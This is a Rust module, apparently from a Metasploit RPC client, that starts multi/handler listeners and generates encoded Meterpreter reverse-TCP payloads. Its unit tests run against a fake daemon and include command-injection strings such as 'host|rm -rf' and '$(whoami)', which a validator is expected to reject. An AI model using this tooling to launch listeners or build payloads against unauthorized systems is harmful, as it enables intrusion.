//! `multi/handler` listener and payload generation, both thin wrappers around
//! `module.execute`: the daemon does all the work, we only validate LHOST/LPORT and
//! shape the options map.

use super::{Connector, Inner};
use crate::protocol::{Command, Event, ListenerSpec, PayloadGenSpec};
use msf_rpc::{ModuleOpts, ModuleType as RpcKind, OptValue};
use std::sync::atomic::Ordering;

const CTX_LISTENER: &str = "Start listener";
const CTX_PAYLOAD_LIST: &str = "List payloads";
const CTX_PAYLOAD: &str = "Generate payload";

/// Host chars accepted for LHOST: IPv4/IPv6 literals and hostname labels. No DNS lookup,
/// no length cap beyond "fits on one line" -- msfrpcd validates the rest.
fn valid_host(host: &str) -> bool {
    !host.is_empty()
        && host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | ':' | '-'))
}

/// `name` without a leading `payload/`.
fn bare_payload(name: &str) -> &str {
    name.strip_prefix("payload/").unwrap_or(name)
}

/// Starts from `extra` (so callers can pass through arbitrary module options), then lets
/// the explicit fields win on a key clash. Empty values are dropped.
fn base_opts(extra: &std::collections::BTreeMap<String, String>) -> ModuleOpts {
    extra
        .iter()
        .filter(|(_, v)| !v.is_empty())
        .map(|(k, v)| (k.clone(), OptValue::Str(v.clone())))
        .collect()
}

pub(super) fn handle<C: Connector>(inner: &std::sync::Arc<Inner<C>>, cmd: Command) {
    match cmd {
        Command::StartListener(spec) => start_listener(inner, spec),
        Command::GeneratePayload(spec) => generate_payload(inner, spec),
        Command::ListPayloads => list_payloads(inner),
        _ => inner.not_implemented("Listener/Payload"),
    }
}

fn list_payloads<C: Connector>(inner: &std::sync::Arc<Inner<C>>) {
    let Some(conn) = inner.require_conn(CTX_PAYLOAD_LIST) else {
        return;
    };
    if conn.payloads_requested.swap(true, Ordering::SeqCst) {
        return;
    }
    inner.spawn_rpc(CTX_PAYLOAD_LIST, move |conn, out| async move {
        let r = conn.client.module_list(RpcKind::Payload).await;
        match r {
            Ok(names) => {
                let names = names.iter().map(|n| format!("payload/{n}")).collect();
                out.emit(Event::PayloadNames(names));
                Ok(())
            }
            Err(e) => {
                // Let the user retry.
                conn.payloads_requested.store(false, Ordering::SeqCst);
                Err(e)
            }
        }
    });
}

fn start_listener<C: Connector>(inner: &std::sync::Arc<Inner<C>>, spec: ListenerSpec) {
    if !valid_host(spec.lhost.trim()) {
        inner.out.error(CTX_LISTENER, "invalid LHOST");
        return;
    }
    if spec.lport == 0 {
        inner
            .out
            .error(CTX_LISTENER, "invalid LPORT: must be 1-65535");
        return;
    }
    inner.spawn_rpc(CTX_LISTENER, move |conn, out| async move {
        let mut opts = base_opts(&spec.options);
        opts.insert(
            "PAYLOAD".into(),
            OptValue::Str(bare_payload(&spec.payload).to_owned()),
        );
        opts.insert("LHOST".into(), OptValue::Str(spec.lhost.clone()));
        opts.insert("LPORT".into(), OptValue::Str(spec.lport.to_string()));

        // Deliberately not RunStarted / RunResult: those drive the Modules tab's `running`.
        let r = conn
            .client
            .module_execute(RpcKind::Exploit, "multi/handler", &opts)
            .await?;
        out.emit(Event::ListenerStarted {
            job_id: r.job_id,
            uuid: r.uuid,
        });
        Ok(())
    });
}

fn generate_payload<C: Connector>(inner: &std::sync::Arc<Inner<C>>, spec: PayloadGenSpec) {
    if !valid_host(spec.lhost.trim()) {
        inner.out.error(CTX_PAYLOAD, "invalid LHOST");
        return;
    }
    if spec.lport == 0 {
        inner
            .out
            .error(CTX_PAYLOAD, "invalid LPORT: must be 1-65535");
        return;
    }
    inner.spawn_rpc(CTX_PAYLOAD, move |conn, out| async move {
        let mut opts = base_opts(&spec.options);
        opts.insert("LHOST".into(), OptValue::Str(spec.lhost.clone()));
        opts.insert("LPORT".into(), OptValue::Str(spec.lport.to_string()));
        opts.insert("Format".into(), OptValue::Str(spec.format.clone()));
        if let Some(enc) = &spec.encoder {
            opts.insert("Encoder".into(), OptValue::Str(enc.clone()));
        }

        let name = bare_payload(&spec.payload).to_owned();
        let r = conn
            .client
            .module_execute(RpcKind::Payload, &name, &opts)
            .await?;
        match r.payload {
            Some(bytes) => out.emit(Event::PayloadGenerated {
                payload: spec.payload.clone(),
                bytes,
            }),
            None => out.error(CTX_PAYLOAD, "the daemon returned no payload data"),
        }
        Ok(())
    });
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::{Engine, EngineHandle, Repaint};
    use crate::protocol::ConnectParams;
    use async_trait::async_trait;
    use msf_rpc::testing::{FakeTransport, map};
    use msf_rpc::{MsfClient, RpcError, RpcTransport};
    use rmpv::Value;
    use secrecy::{ExposeSecret, SecretString};
    use std::collections::BTreeMap;
    use std::sync::{Arc, Mutex};
    use std::time::Duration;

    type Reply = Result<Value, RpcError>;

    #[derive(Default)]
    struct TestTransport {
        fake: FakeTransport,
        calls: Mutex<Vec<(String, Vec<Value>)>>,
    }

    impl TestTransport {
        fn args_of(&self, method: &str) -> Option<Vec<Value>> {
            self.calls
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .iter()
                .find(|c| c.0 == method)
                .map(|c| c.1.clone())
        }

        fn count(&self, method: &str) -> usize {
            self.calls
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .iter()
                .filter(|c| c.0 == method)
                .count()
        }
    }

    struct Shared(Arc<TestTransport>);

    #[async_trait]
    impl RpcTransport for Shared {
        async fn call(&self, method: &str, args: &[Value]) -> Reply {
            self.0
                .calls
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .push((method.to_owned(), args.to_vec()));
            self.0.fake.call(method, args).await
        }
    }

    struct TestConnector(Arc<TestTransport>);

    impl crate::engine::Connector for TestConnector {
        type Transport = Shared;
        fn connect(&self, p: &ConnectParams) -> Result<MsfClient<Shared>, RpcError> {
            let pw = SecretString::from(p.password.expose_secret().to_owned());
            Ok(MsfClient::new(Shared(self.0.clone()), p.user.clone(), pw))
        }
    }

    fn ok() -> Value {
        map([("result", "success".into())])
    }

    fn transport() -> Arc<TestTransport> {
        let t = Arc::new(TestTransport::default());
        let f = &t.fake;
        f.route(
            "auth.login",
            map([("result", "success".into()), ("token", "TOK".into())]),
        );
        f.route("auth.logout", ok());
        f.route(
            "core.version",
            map([
                ("version", "6.4.0".into()),
                ("ruby", "3.3".into()),
                ("api", "1.0".into()),
            ]),
        );
        f.route("db.workspaces", map([("workspaces", Value::Array(vec![]))]));
        f.route("session.list", Value::Map(vec![]));
        f.route("job.list", Value::Map(vec![]));
        f.route(
            "module.execute",
            map([("job_id", 7.into()), ("uuid", "u-1".into())]),
        );
        t
    }

    fn params() -> ConnectParams {
        ConnectParams {
            host: "127.0.0.1".into(),
            port: 55553,
            user: "msf".into(),
            password: SecretString::from("hunter2-secret".to_owned()),
            tls: msf_rpc::TlsPolicy::Verify,
            use_ssl: true,
        }
    }

    struct Rig {
        h: EngineHandle,
        t: Arc<TestTransport>,
        seen: Vec<Event>,
        cursor: usize,
    }

    impl Rig {
        fn new(t: Arc<TestTransport>) -> Self {
            let repaint: Repaint = Arc::new(|| {});
            let h = Engine::spawn(
                tokio::runtime::Handle::current(),
                TestConnector(t.clone()),
                repaint,
            );
            Self {
                h,
                t,
                seen: Vec::new(),
                cursor: 0,
            }
        }

        fn send(&self, c: Command) {
            self.h.send(c);
        }

        fn pull(&mut self) {
            self.seen.extend(self.h.drain_events());
        }

        async fn until(&mut self, pred: impl Fn(&Event) -> bool) -> Event {
            for _ in 0..100_000 {
                self.pull();
                if let Some(i) = self.seen[self.cursor..].iter().position(&pred) {
                    let ev = self.seen[self.cursor + i].clone();
                    self.cursor += i + 1;
                    return ev;
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            panic!("event never arrived; seen: {:?}", self.seen);
        }

        async fn settle(&mut self, d: Duration) {
            tokio::time::sleep(d).await;
            self.pull();
        }

        async fn connect(&mut self) {
            self.send(Command::Connect(params()));
            self.until(|e| matches!(e, Event::Connected { .. })).await;
        }
    }

    fn is_err(e: &Event) -> bool {
        matches!(e, Event::Error(_))
    }

    fn str_entry<'a>(v: &'a Value, key: &str) -> Option<&'a str> {
        match v {
            Value::Map(m) => m
                .iter()
                .find(|(k, _)| k.as_str() == Some(key))
                .and_then(|(_, v)| v.as_str()),
            _ => None,
        }
    }

    fn listener_spec() -> ListenerSpec {
        ListenerSpec {
            payload: "payload/windows/meterpreter/reverse_tcp".into(),
            lhost: "10.0.0.1".into(),
            lport: 4444,
            options: BTreeMap::from([("EXITFUNC".into(), "thread".into())]),
        }
    }

    fn gen_spec() -> PayloadGenSpec {
        PayloadGenSpec {
            payload: "payload/windows/meterpreter/reverse_tcp".into(),
            lhost: "10.0.0.1".into(),
            lport: 4444,
            format: "exe".into(),
            encoder: Some("x86/shikata_ga_nai".into()),
            options: BTreeMap::new(),
        }
    }

    #[tokio::test(start_paused = true)]
    async fn listener_happy_path_sends_expected_options() {
        let mut r = Rig::new(transport());
        r.connect().await;
        r.send(Command::StartListener(listener_spec()));
        let Event::ListenerStarted { job_id, uuid } = r
            .until(|e| matches!(e, Event::ListenerStarted { .. }))
            .await
        else {
            panic!("not a listener result");
        };
        assert_eq!((job_id, uuid.as_str()), (Some(7), "u-1"));
        r.settle(Duration::from_millis(50)).await;
        assert!(
            !r.seen
                .iter()
                .any(|e| matches!(e, Event::RunStarted { .. } | Event::RunResult(_))),
            "a listener must not drive the Modules tab's run state"
        );

        let args = r.t.args_of("module.execute").unwrap_or_default();
        assert_eq!(args.get(1).and_then(Value::as_str), Some("exploit"));
        assert_eq!(args.get(2).and_then(Value::as_str), Some("multi/handler"));
        let opts = args.get(3).cloned().unwrap_or(Value::Nil);
        assert_eq!(
            str_entry(&opts, "PAYLOAD"),
            Some("windows/meterpreter/reverse_tcp")
        );
        assert_eq!(str_entry(&opts, "LHOST"), Some("10.0.0.1"));
        assert_eq!(str_entry(&opts, "LPORT"), Some("4444"));
        assert_eq!(str_entry(&opts, "EXITFUNC"), Some("thread"));
    }

    #[tokio::test(start_paused = true)]
    async fn listener_rejects_bad_host_and_port_without_any_rpc_call() {
        let mut r = Rig::new(transport());
        r.connect().await;
        let before = r.t.count("module.execute");

        r.send(Command::StartListener(ListenerSpec {
            lhost: "evil;host".into(),
            ..listener_spec()
        }));
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_LISTENER && u.message.contains("LHOST"))
        );

        r.send(Command::StartListener(ListenerSpec {
            lport: 0,
            ..listener_spec()
        }));
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_LISTENER && u.message.contains("LPORT"))
        );

        r.settle(Duration::from_millis(50)).await;
        assert_eq!(
            r.t.count("module.execute"),
            before,
            "no RPC call on rejection"
        );
    }

    #[tokio::test(start_paused = true)]
    async fn listener_daemon_error_is_surfaced() {
        let t = transport();
        t.fake.route(
            "module.execute",
            map([
                ("error", true.into()),
                ("error_class", "Msf::RPC::Exception".into()),
                ("error_message", "Rex::AddressInUse".into()),
            ]),
        );
        let mut r = Rig::new(t);
        r.connect().await;
        r.send(Command::StartListener(listener_spec()));
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_LISTENER && u.message.contains("Rex::AddressInUse"))
        );
        r.settle(Duration::from_millis(50)).await;
        assert!(
            !r.seen.iter().any(|e| matches!(
                e,
                Event::RunStarted { .. } | Event::RunResult(_) | Event::ListenerStarted { .. }
            )),
            "a failed listener start emits only the error"
        );
    }

    #[tokio::test(start_paused = true)]
    async fn list_payloads_is_prefixed_once_per_connection_and_leaves_modules_alone() {
        let t = transport();
        t.fake.route(
            "module.payloads",
            map([(
                "modules",
                Value::Array(vec![
                    "windows/shell/reverse_tcp".into(),
                    "cmd/unix/x".into(),
                ]),
            )]),
        );
        let mut r = Rig::new(t);
        r.connect().await;
        r.send(Command::ListPayloads);
        r.send(Command::ListPayloads);
        let Event::PayloadNames(names) = r.until(|e| matches!(e, Event::PayloadNames(_))).await
        else {
            panic!("not payload names");
        };
        assert_eq!(
            names,
            ["payload/windows/shell/reverse_tcp", "payload/cmd/unix/x"]
        );
        r.settle(Duration::from_millis(50)).await;
        assert_eq!(r.t.count("module.payloads"), 1, "fetched once");
        assert!(!r.seen.iter().any(|e| matches!(e, Event::Modules(_))));
        assert_eq!(r.t.count("module.exploits"), 0);
    }

    #[tokio::test(start_paused = true)]
    async fn list_payloads_failure_is_surfaced_and_can_be_retried() {
        let t = transport();
        t.fake.route(
            "module.payloads",
            map([
                ("error", true.into()),
                ("error_class", "Msf::RPC::Exception".into()),
                ("error_message", "boom".into()),
            ]),
        );
        let mut r = Rig::new(t);
        r.connect().await;
        r.send(Command::ListPayloads);
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_PAYLOAD_LIST && u.message.contains("boom"))
        );
        r.send(Command::ListPayloads);
        r.until(is_err).await;
        assert_eq!(r.t.count("module.payloads"), 2, "a failed fetch is retried");
    }

    #[tokio::test(start_paused = true)]
    async fn generate_payload_sends_expected_options_and_keeps_bytes() {
        let t = transport();
        t.fake.route(
            "module.execute",
            map([
                ("job_id", Value::Nil),
                ("uuid", "u-9".into()),
                ("payload", Value::Binary(vec![0x4d, 0x5a, 0x90, 0x00])),
            ]),
        );
        let mut r = Rig::new(t);
        r.connect().await;
        r.send(Command::GeneratePayload(gen_spec()));
        let ev = r
            .until(|e| matches!(e, Event::PayloadGenerated { .. }))
            .await;
        let Event::PayloadGenerated { payload, bytes } = ev else {
            panic!("not generated");
        };
        assert_eq!(payload, "payload/windows/meterpreter/reverse_tcp");
        assert_eq!(bytes, vec![0x4d, 0x5a, 0x90, 0x00]);

        let args = r.t.args_of("module.execute").unwrap_or_default();
        assert_eq!(args.get(1).and_then(Value::as_str), Some("payload"));
        assert_eq!(
            args.get(2).and_then(Value::as_str),
            Some("windows/meterpreter/reverse_tcp")
        );
        let opts = args.get(3).cloned().unwrap_or(Value::Nil);
        assert_eq!(str_entry(&opts, "LHOST"), Some("10.0.0.1"));
        assert_eq!(str_entry(&opts, "LPORT"), Some("4444"));
        assert_eq!(str_entry(&opts, "Format"), Some("exe"));
        assert_eq!(str_entry(&opts, "Encoder"), Some("x86/shikata_ga_nai"));
    }

    #[tokio::test(start_paused = true)]
    async fn generate_payload_rejects_bad_host_and_port_without_any_rpc_call() {
        let mut r = Rig::new(transport());
        r.connect().await;
        let before = r.t.count("module.execute");

        r.send(Command::GeneratePayload(PayloadGenSpec {
            lhost: "".into(),
            ..gen_spec()
        }));
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_PAYLOAD && u.message.contains("LHOST"))
        );

        r.send(Command::GeneratePayload(PayloadGenSpec {
            lport: 0,
            ..gen_spec()
        }));
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_PAYLOAD && u.message.contains("LPORT"))
        );

        r.settle(Duration::from_millis(50)).await;
        assert_eq!(
            r.t.count("module.execute"),
            before,
            "no RPC call on rejection"
        );
    }

    #[tokio::test(start_paused = true)]
    async fn generate_payload_daemon_error_is_surfaced() {
        let t = transport();
        t.fake.route(
            "module.execute",
            map([
                ("error", true.into()),
                ("error_class", "Msf::RPC::Exception".into()),
                ("error_message", "Invalid format".into()),
            ]),
        );
        let mut r = Rig::new(t);
        r.connect().await;
        r.send(Command::GeneratePayload(gen_spec()));
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_PAYLOAD && u.message.contains("Invalid format"))
        );
    }

    #[tokio::test(start_paused = true)]
    async fn generate_payload_no_bytes_returned_is_an_error() {
        let t = transport();
        t.fake.route(
            "module.execute",
            map([("job_id", Value::Nil), ("uuid", "u".into())]),
        );
        let mut r = Rig::new(t);
        r.connect().await;
        r.send(Command::GeneratePayload(gen_spec()));
        let ev = r.until(is_err).await;
        assert!(
            matches!(&ev, Event::Error(u) if u.context == CTX_PAYLOAD && u.message.contains("no payload data"))
        );
    }

    #[test]
    fn valid_host_accepts_ipv4_ipv6_and_hostnames_rejects_shell_metachars() {
        for h in ["10.0.0.1", "::1", "fe80::1", "example.com", "my-host"] {
            assert!(valid_host(h), "{h}");
        }
        for h in ["", "evil;host", "a b", "host|rm -rf", "$(whoami)"] {
            assert!(!valid_host(h), "{h}");
        }
    }
}
